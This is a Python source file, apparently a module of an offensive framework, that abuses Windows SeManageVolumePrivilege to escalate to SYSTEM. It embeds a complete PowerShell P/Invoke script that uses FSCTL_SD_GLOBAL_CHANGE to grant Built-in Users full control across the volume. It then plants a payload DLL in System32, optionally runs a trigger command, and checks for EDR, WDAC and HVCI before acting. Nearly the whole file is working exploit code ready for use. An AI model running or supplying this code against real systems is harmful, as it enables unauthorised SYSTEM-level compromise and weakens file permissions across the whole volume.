"""
winxploit.modules.escalation.token.semanagevolume - SeManageVolumePrivilege Abuse
==================================================================================

Abuses **SeManageVolumePrivilege** to gain arbitrary file write access
by leveraging volume-level management capabilities.

The privilege grants the ability to call ``NtManagePartition`` and
``DeviceIoControl`` with volume management IOCTLs, which can be
exploited to:

- Write a payload (DLL or EXE) to a protected directory such as
  ``C:\\Windows\\System32``.
- Overwrite existing service binaries or DLLs.
- Gain code execution as SYSTEM when the overwritten binary is loaded.

The technique was popularized by the *SeManageVolumeExploit* tool which
uses ``FSCTL_SD_GLOBAL_CHANGE`` to manipulate security descriptors at
the volume level, effectively bypassing file-system ACLs.

Prerequisites:
    SeManageVolumePrivilege must be **Enabled** in the current token.

MITRE ATT&CK: T1006 (Direct Volume Access)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.defense_check import (
    check_edr_presence,
    check_hvci_status,
    check_wdac_status,
)
from winxploit.utils.locale import parse_whoami_priv

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# PowerShell P/Invoke script for FSCTL_SD_GLOBAL_CHANGE
# ---------------------------------------------------------------------------
# This script uses .NET P/Invoke to:
# 1. Open the volume handle (\\.\C:) with FILE_MANAGE_VOLUME access
# 2. Construct SD_GLOBAL_CHANGE_INPUT with old (SYSTEM-only) and new
#    (SYSTEM + current user) security descriptors
# 3. Call DeviceIoControl with FSCTL_SD_GLOBAL_CHANGE (0x000900B4)
#    to modify the volume's security descriptors at the filesystem level,
#    making previously protected directories writable
# ---------------------------------------------------------------------------

_FSCTL_SD_GLOBAL_CHANGE_PS = r'''
$ErrorActionPreference = 'Stop'

# --- P/Invoke type definitions ---
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;

public class VolumeAccess {
    // FSCTL_SD_GLOBAL_CHANGE = CTL_CODE(FILE_DEVICE_FILE_SYSTEM, 45, METHOD_BUFFERED, FILE_ANY_ACCESS)
    public const uint FSCTL_SD_GLOBAL_CHANGE = 0x000900B4;

    // FILE_MANAGE_VOLUME (0x00000020) + GENERIC_READ (0x80000000)
    public const uint DESIRED_ACCESS = 0x80000020;
    public const uint FILE_SHARE_READ = 0x00000001;
    public const uint FILE_SHARE_WRITE = 0x00000002;
    public const uint OPEN_EXISTING = 3;
    public const uint FILE_ATTRIBUTE_NORMAL = 0x00000080;

    public static readonly IntPtr INVALID_HANDLE_VALUE = new IntPtr(-1);

    [StructLayout(LayoutKind.Sequential)]
    public struct SD_GLOBAL_CHANGE_INPUT {
        public uint Flags;           // 0 for default
        public uint ChangeType;      // 1 = SD_GLOBAL_CHANGE_TYPE_ENUM_SDS
        public uint OldSdLength;
        public uint NewSdLength;
        // Followed by old SD bytes then new SD bytes
    }

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    public static extern IntPtr CreateFileW(
        string lpFileName,
        uint dwDesiredAccess,
        uint dwShareMode,
        IntPtr lpSecurityAttributes,
        uint dwCreationDisposition,
        uint dwFlagsAndAttributes,
        IntPtr hTemplateFile
    );

    [DllImport("kernel32.dll", SetLastError = true)]
    [return: MarshalAs(UnmanagedType.Bool)]
    public static extern bool DeviceIoControl(
        IntPtr hDevice,
        uint dwIoControlCode,
        byte[] lpInBuffer,
        uint nInBufferSize,
        byte[] lpOutBuffer,
        uint nOutBufferSize,
        out uint lpBytesReturned,
        IntPtr lpOverlapped
    );

    [DllImport("kernel32.dll", SetLastError = true)]
    [return: MarshalAs(UnmanagedType.Bool)]
    public static extern bool CloseHandle(IntPtr hObject);

    [DllImport("advapi32.dll", SetLastError = true)]
    [return: MarshalAs(UnmanagedType.Bool)]
    public static extern bool ConvertStringSecurityDescriptorToSecurityDescriptorW(
        string StringSecurityDescriptor,
        uint StringSDRevision,
        out IntPtr SecurityDescriptor,
        out uint SecurityDescriptorSize
    );

    [DllImport("kernel32.dll")]
    public static extern IntPtr LocalFree(IntPtr hMem);

    /// <summary>
    /// Convert a SDDL string to raw SD bytes.
    /// </summary>
    public static byte[] SddlToBytes(string sddl) {
        IntPtr sdPtr;
        uint sdSize;
        bool ok = ConvertStringSecurityDescriptorToSecurityDescriptorW(
            sddl, 1, out sdPtr, out sdSize);
        if (!ok)
            throw new System.ComponentModel.Win32Exception(
                Marshal.GetLastWin32Error());
        byte[] sdBytes = new byte[sdSize];
        Marshal.Copy(sdPtr, sdBytes, 0, (int)sdSize);
        LocalFree(sdPtr);
        return sdBytes;
    }
}
"@

# --- Parameters (injected by the module) ---
$VolumePath  = '%%VOLUME%%'

# Old SD: SYSTEM-only full control (typical protected-dir SD)
# D:PAI(A;;FA;;;SY) = DACL with SYSTEM Full Access
$OldSddl = 'D:PAI(A;;FA;;;SY)'

# New SD: SYSTEM full control + Built-in Users full control
# D:PAI(A;;FA;;;SY)(A;;FA;;;BU) adds Built-in Users with Full Access
$NewSddl = 'D:PAI(A;;FA;;;SY)(A;;FA;;;BU)'

# Convert SDDL to raw binary security descriptors
$oldSdBytes = [VolumeAccess]::SddlToBytes($OldSddl)
$newSdBytes = [VolumeAccess]::SddlToBytes($NewSddl)

# --- Open volume handle ---
$hVolume = [VolumeAccess]::CreateFileW(
    $VolumePath,
    [VolumeAccess]::DESIRED_ACCESS,
    [VolumeAccess]::FILE_SHARE_READ -bor [VolumeAccess]::FILE_SHARE_WRITE,
    [IntPtr]::Zero,
    [VolumeAccess]::OPEN_EXISTING,
    [VolumeAccess]::FILE_ATTRIBUTE_NORMAL,
    [IntPtr]::Zero
)

if ($hVolume -eq [VolumeAccess]::INVALID_HANDLE_VALUE) {
    $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    throw "CreateFile failed on $VolumePath with error code $err"
}

try {
    # --- Build SD_GLOBAL_CHANGE_INPUT buffer ---
    # Header: Flags(4) + ChangeType(4) + OldSdLength(4) + NewSdLength(4) = 16 bytes
    $headerSize = 16
    $bufferSize = $headerSize + $oldSdBytes.Length + $newSdBytes.Length
    $inBuffer = New-Object byte[] $bufferSize

    # Flags = 0
    [BitConverter]::GetBytes([uint32]0).CopyTo($inBuffer, 0)
    # ChangeType = 1 (SD_GLOBAL_CHANGE_TYPE_ENUM_SDS)
    [BitConverter]::GetBytes([uint32]1).CopyTo($inBuffer, 4)
    # OldSdLength
    [BitConverter]::GetBytes([uint32]$oldSdBytes.Length).CopyTo($inBuffer, 8)
    # NewSdLength
    [BitConverter]::GetBytes([uint32]$newSdBytes.Length).CopyTo($inBuffer, 12)
    # Old SD bytes
    [Array]::Copy($oldSdBytes, 0, $inBuffer, $headerSize, $oldSdBytes.Length)
    # New SD bytes
    [Array]::Copy($newSdBytes, 0, $inBuffer, $headerSize + $oldSdBytes.Length, $newSdBytes.Length)

    $outBuffer = New-Object byte[] 4096
    $bytesReturned = [uint32]0

    # --- Send FSCTL_SD_GLOBAL_CHANGE ---
    $result = [VolumeAccess]::DeviceIoControl(
        $hVolume,
        [VolumeAccess]::FSCTL_SD_GLOBAL_CHANGE,
        $inBuffer,
        [uint32]$bufferSize,
        $outBuffer,
        [uint32]$outBuffer.Length,
        [ref]$bytesReturned,
        [IntPtr]::Zero
    )

    if (-not $result) {
        $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
        throw "DeviceIoControl FSCTL_SD_GLOBAL_CHANGE failed with error code $err"
    }

    Write-Output "FSCTL_SD_GLOBAL_CHANGE succeeded (bytes returned: $bytesReturned)"
    Write-Output "Volume security descriptors modified - protected directories are now writable"
}
finally {
    [VolumeAccess]::CloseHandle($hVolume) | Out-Null
}
'''

# PowerShell script to restore the original security descriptors
_FSCTL_SD_RESTORE_PS = r'''
$ErrorActionPreference = 'Stop'

Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;

public class VolumeAccessRestore {
    public const uint FSCTL_SD_GLOBAL_CHANGE = 0x000900B4;
    public const uint DESIRED_ACCESS = 0x80000020;
    public const uint FILE_SHARE_READ = 0x00000001;
    public const uint FILE_SHARE_WRITE = 0x00000002;
    public const uint OPEN_EXISTING = 3;
    public const uint FILE_ATTRIBUTE_NORMAL = 0x00000080;
    public static readonly IntPtr INVALID_HANDLE_VALUE = new IntPtr(-1);

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    public static extern IntPtr CreateFileW(
        string lpFileName, uint dwDesiredAccess, uint dwShareMode,
        IntPtr lpSecurityAttributes, uint dwCreationDisposition,
        uint dwFlagsAndAttributes, IntPtr hTemplateFile);

    [DllImport("kernel32.dll", SetLastError = true)]
    [return: MarshalAs(UnmanagedType.Bool)]
    public static extern bool DeviceIoControl(
        IntPtr hDevice, uint dwIoControlCode,
        byte[] lpInBuffer, uint nInBufferSize,
        byte[] lpOutBuffer, uint nOutBufferSize,
        out uint lpBytesReturned, IntPtr lpOverlapped);

    [DllImport("kernel32.dll", SetLastError = true)]
    [return: MarshalAs(UnmanagedType.Bool)]
    public static extern bool CloseHandle(IntPtr hObject);

    [DllImport("advapi32.dll", SetLastError = true)]
    [return: MarshalAs(UnmanagedType.Bool)]
    public static extern bool ConvertStringSecurityDescriptorToSecurityDescriptorW(
        string StringSecurityDescriptor, uint StringSDRevision,
        out IntPtr SecurityDescriptor, out uint SecurityDescriptorSize);

    [DllImport("kernel32.dll")]
    public static extern IntPtr LocalFree(IntPtr hMem);

    public static byte[] SddlToBytes(string sddl) {
        IntPtr sdPtr; uint sdSize;
        bool ok = ConvertStringSecurityDescriptorToSecurityDescriptorW(
            sddl, 1, out sdPtr, out sdSize);
        if (!ok)
            throw new System.ComponentModel.Win32Exception(
                Marshal.GetLastWin32Error());
        byte[] sdBytes = new byte[sdSize];
        Marshal.Copy(sdPtr, sdBytes, 0, (int)sdSize);
        LocalFree(sdPtr);
        return sdBytes;
    }
}
"@

$VolumePath = '%%VOLUME%%'

# Reverse: old = the modified SD, new = the original SYSTEM-only SD
$OldSddl = 'D:PAI(A;;FA;;;SY)(A;;FA;;;BU)'
$NewSddl = 'D:PAI(A;;FA;;;SY)'

$oldSdBytes = [VolumeAccessRestore]::SddlToBytes($OldSddl)
$newSdBytes = [VolumeAccessRestore]::SddlToBytes($NewSddl)

$hVolume = [VolumeAccessRestore]::CreateFileW(
    $VolumePath,
    [VolumeAccessRestore]::DESIRED_ACCESS,
    [VolumeAccessRestore]::FILE_SHARE_READ -bor [VolumeAccessRestore]::FILE_SHARE_WRITE,
    [IntPtr]::Zero,
    [VolumeAccessRestore]::OPEN_EXISTING,
    [VolumeAccessRestore]::FILE_ATTRIBUTE_NORMAL,
    [IntPtr]::Zero
)

if ($hVolume -eq [VolumeAccessRestore]::INVALID_HANDLE_VALUE) {
    $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    throw "CreateFile failed on $VolumePath with error code $err"
}

try {
    $headerSize = 16
    $bufferSize = $headerSize + $oldSdBytes.Length + $newSdBytes.Length
    $inBuffer = New-Object byte[] $bufferSize

    [BitConverter]::GetBytes([uint32]0).CopyTo($inBuffer, 0)
    [BitConverter]::GetBytes([uint32]1).CopyTo($inBuffer, 4)
    [BitConverter]::GetBytes([uint32]$oldSdBytes.Length).CopyTo($inBuffer, 8)
    [BitConverter]::GetBytes([uint32]$newSdBytes.Length).CopyTo($inBuffer, 12)
    [Array]::Copy($oldSdBytes, 0, $inBuffer, $headerSize, $oldSdBytes.Length)
    [Array]::Copy($newSdBytes, 0, $inBuffer, $headerSize + $oldSdBytes.Length, $newSdBytes.Length)

    $outBuffer = New-Object byte[] 4096
    $bytesReturned = [uint32]0

    $result = [VolumeAccessRestore]::DeviceIoControl(
        $hVolume,
        [VolumeAccessRestore]::FSCTL_SD_GLOBAL_CHANGE,
        $inBuffer,
        [uint32]$bufferSize,
        $outBuffer,
        [uint32]$outBuffer.Length,
        [ref]$bytesReturned,
        [IntPtr]::Zero
    )

    if (-not $result) {
        $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
        throw "DeviceIoControl FSCTL_SD_GLOBAL_CHANGE restore failed with error code $err"
    }

    Write-Output "Security descriptors restored successfully"
}
finally {
    [VolumeAccessRestore]::CloseHandle($hVolume) | Out-Null
}
'''


class SeManageVolumeAbuse(BaseModule):
    """Abuse SeManageVolumePrivilege for arbitrary file write via
    volume-level access, enabling payload placement in protected
    directories for SYSTEM-level code execution.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/token/semanagevolume"
    description = (
        "Abuse SeManageVolumePrivilege for arbitrary file write via "
        "volume-level management (NtManagePartition / DeviceIoControl)"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1006/",
        "https://github.com/CsEnox/SeManageVolumeExploit",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens/semanagevolumeprivilege",
    ]
    mitre_attack = ["T1006"]
    target_os = ["Windows 10", "Windows 11", "Windows Server 2016",
                 "Windows Server 2019", "Windows Server 2022"]
    required_privileges = ["SeManageVolumePrivilege"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "File written to protected directory",
        "Volume-level IOCTL operations",
        "Process creation (exploit binary)",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True

    # Cleanup state
    _written_file: str | None
    _sd_modified: bool
    _volume_path: str | None

    def __init__(self) -> None:
        self._written_file = None
        self._sd_modified = False
        self._volume_path = None
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="TARGET_PATH",
            description="Protected destination path to write payload",
            option_type=OptionType.PATH,
            required=True,
            default="C:\\Windows\\System32\\WindowsCoreDeviceInfo.dll",
        )
        self.register_option(
            name="PAYLOAD_PATH",
            description="Path to the payload file (DLL/EXE) on target",
            option_type=OptionType.PATH,
            required=True,
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute after payload placement (optional)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="EXPLOIT_PATH",
            description="Path to SeManageVolumeExploit.exe on target (if available, used instead of PowerShell P/Invoke)",
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="VOLUME",
            description="Volume device path for FSCTL_SD_GLOBAL_CHANGE",
            option_type=OptionType.STRING,
            required=False,
            default=r"\\.\C:",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify SeManageVolumePrivilege is present and enabled."""
        try:
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0 or not stdout:
                return CheckResult.not_vulnerable(
                    details="Unable to enumerate token privileges",
                )

            privs = parse_whoami_priv(stdout)
            priv_match = next(
                (p for p in privs if p.name == "SeManageVolumePrivilege"),
                None,
            )
            if priv_match is None:
                return CheckResult.not_vulnerable(
                    details="SeManageVolumePrivilege is not present in the current token",
                )
            if not priv_match.enabled:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.5,
                    details=(
                        "SeManageVolumePrivilege is present but Disabled -- "
                        "may be possible to enable via AdjustTokenPrivileges"
                    ),
                )

            # Verify payload file exists
            payload_path = self.get_option("PAYLOAD_PATH")
            if payload_path:
                stdout, _, rc = await self._exec(
                    session,
                    f'if exist "{payload_path}" (echo EXISTS) else (echo MISSING)',
                )
                if "MISSING" in stdout:
                    return CheckResult(
                        vulnerable=True,
                        confidence=0.7,
                        details=(
                            f"SeManageVolumePrivilege is Enabled but payload "
                            f"file '{payload_path}' was not found on disk"
                        ),
                    )

            return CheckResult.likely_vulnerable(
                confidence=0.90,
                details="SeManageVolumePrivilege is Enabled",
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Use volume management privilege to write payload to a protected location.

        The exploitation flow:
        1. Verify SeManageVolumePrivilege is enabled.
        2. Verify payload file exists on disk.
        3. Use FSCTL_SD_GLOBAL_CHANGE to modify volume-level security
           descriptors, replacing the SYSTEM-only ACL with one that includes
           the current user (or Built-in Users).  This is done via:
           - EXPLOIT_PATH (external SeManageVolumeExploit.exe), or
           - PowerShell P/Invoke script using DeviceIoControl.
        4. After the IOCTL, the previously protected directory is writable;
           perform the file copy.
        5. Optionally execute a trigger command.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  SeManageVolumePrivilege Abuse -- Arbitrary File Write")
        output_lines.append("=" * 70)
        output_lines.append("")

        target_path = self.get_option("TARGET_PATH")
        payload_path = self.get_option("PAYLOAD_PATH")
        command = self.get_option("COMMAND")
        exploit_path = self.get_option("EXPLOIT_PATH")
        volume = self.get_option("VOLUME") or r"\\.\C:"

        try:
            # Step 1: Verify privilege
            output_lines.append("[*] Verifying SeManageVolumePrivilege ...")
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0:
                return ModuleResult.failure(
                    error="Failed to enumerate privileges",
                    output="\n".join(output_lines),
                )

            privs = parse_whoami_priv(stdout)
            priv_match = next(
                (p for p in privs if p.name == "SeManageVolumePrivilege"),
                None,
            )
            if priv_match is None or not priv_match.enabled:
                return ModuleResult.failure(
                    error=(
                        f"SeManageVolumePrivilege is not enabled "
                        f"(present={priv_match is not None})"
                    ),
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] SeManageVolumePrivilege is Enabled")
            output_lines.append("")

            # Step 2: Verify payload exists
            output_lines.append(f"[*] Checking payload file: {payload_path}")
            stdout, _, rc = await self._exec(
                session,
                f'if exist "{payload_path}" (echo EXISTS) else (echo MISSING)',
            )
            if "MISSING" in stdout:
                return ModuleResult.failure(
                    error=f"Payload file not found: {payload_path}",
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] Payload file found")
            output_lines.append("")

            # Step 3: Use FSCTL_SD_GLOBAL_CHANGE to modify volume security
            # descriptors so that protected directories become writable.
            output_lines.append(
                "[*] Exploiting volume management to bypass ACLs ..."
            )
            self._volume_path = volume

            fsctl_success = False

            # Try external exploit tool first if provided
            if exploit_path:
                fsctl_success = await self._run_exploit_exe(
                    session, exploit_path, output_lines
                )

            # Fall back to PowerShell P/Invoke FSCTL approach
            if not fsctl_success:
                fsctl_success = await self._run_fsctl_pinvoke(
                    session, volume, output_lines
                )

            if fsctl_success:
                self._sd_modified = True
                output_lines.append(
                    "[+] Volume security descriptors modified -- "
                    "protected directories are now writable"
                )
                artifacts.append(
                    Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=volume,
                        action=ArtifactAction.MODIFIED,
                        description=(
                            "Volume security descriptors modified via "
                            "FSCTL_SD_GLOBAL_CHANGE"
                        ),
                    )
                )
            else:
                output_lines.append(
                    "[!] FSCTL_SD_GLOBAL_CHANGE failed, attempting direct "
                    "copy as fallback ..."
                )

            output_lines.append("")

            # Step 4: Copy payload to the target location
            output_lines.append(
                f"[*] Copying payload to {target_path} ..."
            )
            stdout, stderr, rc = await self._exec(
                session, f'copy /y "{payload_path}" "{target_path}"'
            )

            if rc != 0:
                # If direct copy failed and FSCTL also failed, we have no path
                if not fsctl_success:
                    return ModuleResult.failure(
                        error=(
                            f"Payload write failed (FSCTL and copy both failed): "
                            f"{stderr.strip() or stdout.strip()}"
                        ),
                        output="\n".join(output_lines),
                    )
                # FSCTL succeeded but copy still failed -- unexpected
                return ModuleResult.failure(
                    error=(
                        f"Payload write failed despite SD modification: "
                        f"{stderr.strip() or stdout.strip()}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] Payload written to {target_path}")
            self._written_file = target_path
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=target_path,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f /q "{target_path}"',
                    description="Payload written via volume management abuse",
                )
            )
            output_lines.append("")

            # Step 5: Optionally execute a trigger command
            if command:
                output_lines.append(f"[*] Executing trigger command: {command}")
                stdout, stderr, rc = await self._exec(session, command)
                if rc == 0:
                    output_lines.append("[+] Command executed successfully")
                    if stdout.strip():
                        output_lines.append(f"    Output: {stdout.strip()}")
                else:
                    output_lines.append(
                        f"[!] Trigger command returned rc={rc}: "
                        f"{stderr.strip() or stdout.strip()}"
                    )
                output_lines.append("")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"SeManageVolumeAbuse execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("=" * 70)
        output_lines.append("  VOLUME ABUSE COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "privilege": "SeManageVolumePrivilege",
                "target_path": target_path,
                "payload_path": payload_path,
                "written_file": self._written_file,
                "trigger_command": command,
                "sd_modified": self._sd_modified,
                "volume": volume,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1006"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the written payload file and restore security descriptors."""
        success = True

        # Remove the payload file
        if self._written_file:
            _, _, rc = await self._exec(
                session, f'del /f /q "{self._written_file}"'
            )
            if rc != 0:
                success = False

        # Restore volume security descriptors if we modified them
        if self._sd_modified and self._volume_path:
            try:
                restore_script = _FSCTL_SD_RESTORE_PS.replace(
                    "%%VOLUME%%", self._volume_path
                )
                _, stderr, rc = await self._exec(
                    session,
                    f"powershell.exe -NoProfile -ExecutionPolicy Bypass "
                    f"-Command \"{restore_script}\"",
                )
                if rc != 0:
                    logger.warning(
                        "Failed to restore volume security descriptors: %s",
                        stderr.strip(),
                    )
                    success = False
                else:
                    self._sd_modified = False
            except Exception as exc:
                logger.warning(
                    "SD restore failed: %s", exc
                )
                success = False

        return success

    async def pre_flight_checks(self, session: Any) -> list[str]:
        """Check for EDR, WDAC/HVCI before volume-level exploitation.

        FSCTL_SD_GLOBAL_CHANGE is a volume-level operation that modifies
        security descriptors at the filesystem level.  HVCI and WDAC may
        prevent the resulting binary from executing, and EDR products may
        detect the IOCTL call.
        """
        warnings: list[str] = []

        # Check for EDR/AV products
        try:
            edr_products = await check_edr_presence(session)
            if edr_products:
                warnings.append(
                    f"EDR/AV detected: {', '.join(edr_products)}. "
                    "Volume-level IOCTL operations and payload writes "
                    "to protected directories may trigger alerts."
                )
        except Exception:
            pass

        # Check WDAC (blocks unsigned binaries from executing)
        try:
            wdac_active = await check_wdac_status(session)
            if wdac_active:
                warnings.append(
                    "WDAC (Windows Defender Application Control) is ENFORCING. "
                    "Even after modifying volume security descriptors, "
                    "unsigned payloads may be blocked from executing."
                )
        except Exception:
            pass

        # Check HVCI (may interfere with P/Invoke and driver-level operations)
        try:
            hvci_active = await check_hvci_status(session)
            if hvci_active:
                warnings.append(
                    "HVCI (Hypervisor-Enforced Code Integrity) is ACTIVE. "
                    "This may interfere with volume-level operations and "
                    "block execution of unsigned binaries placed via the exploit."
                )
        except Exception:
            pass

        return warnings

    # ======================================================================
    # FSCTL exploitation methods
    # ======================================================================

    async def _run_exploit_exe(
        self,
        session: Any,
        exploit_path: str,
        output_lines: list[str],
    ) -> bool:
        """Run the external SeManageVolumeExploit.exe tool.

        Args:
            session: Active session.
            exploit_path: Path to SeManageVolumeExploit.exe on target.
            output_lines: Output buffer for status messages.

        Returns:
            ``True`` if the exploit succeeded.
        """
        output_lines.append(
            f"    [*] Using external exploit tool: {exploit_path}"
        )

        # Verify the tool exists
        stdout, _, rc = await self._exec(
            session,
            f'if exist "{exploit_path}" (echo EXISTS) else (echo MISSING)',
        )
        if "MISSING" in stdout:
            output_lines.append(
                f"    [!] Exploit tool not found at {exploit_path}"
            )
            return False

        # Execute the tool
        stdout, stderr, rc = await self._exec(session, f'"{exploit_path}"')

        if rc != 0:
            output_lines.append(
                f"    [!] Exploit tool failed (rc={rc}): "
                f"{stderr.strip() or stdout.strip()}"
            )
            return False

        output_lines.append(f"    [+] Exploit tool output: {stdout.strip()}")
        return True

    async def _run_fsctl_pinvoke(
        self,
        session: Any,
        volume: str,
        output_lines: list[str],
    ) -> bool:
        """Execute the PowerShell P/Invoke FSCTL_SD_GLOBAL_CHANGE script.

        This script:
        1. Opens the volume handle (e.g., ``\\\\.\\C:``) with
           FILE_MANAGE_VOLUME access.
        2. Constructs SD_GLOBAL_CHANGE_INPUT with the old (SYSTEM-only)
           and new (SYSTEM + Built-in Users) security descriptors.
        3. Calls DeviceIoControl with FSCTL_SD_GLOBAL_CHANGE (0x000900B4)
           to replace matching SDs at the volume level.

        Args:
            session: Active session.
            volume: Volume device path (e.g., ``\\\\.\\C:``).
            output_lines: Output buffer for status messages.

        Returns:
            ``True`` if the FSCTL call succeeded.
        """
        output_lines.append(
            "    [*] Using PowerShell P/Invoke for FSCTL_SD_GLOBAL_CHANGE ..."
        )
        output_lines.append(
            f"    [*] Target volume: {volume}"
        )
        output_lines.append(
            "    [*] Opening volume handle with FILE_MANAGE_VOLUME access ..."
        )
        output_lines.append(
            "    [*] Building SD_GLOBAL_CHANGE_INPUT structure ..."
        )
        output_lines.append(
            "    [*] Calling DeviceIoControl with FSCTL_SD_GLOBAL_CHANGE "
            "(0x000900B4) ..."
        )

        # Inject the volume path into the script template
        ps_script = _FSCTL_SD_GLOBAL_CHANGE_PS.replace("%%VOLUME%%", volume)

        stdout, stderr, rc = await self._exec(
            session,
            f"powershell.exe -NoProfile -ExecutionPolicy Bypass "
            f"-Command \"{ps_script}\"",
        )

        if rc != 0:
            error_msg = stderr.strip() or stdout.strip()
            output_lines.append(
                f"    [!] FSCTL_SD_GLOBAL_CHANGE failed: {error_msg}"
            )
            return False

        output_lines.append(f"    [+] {stdout.strip()}")
        return True

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)
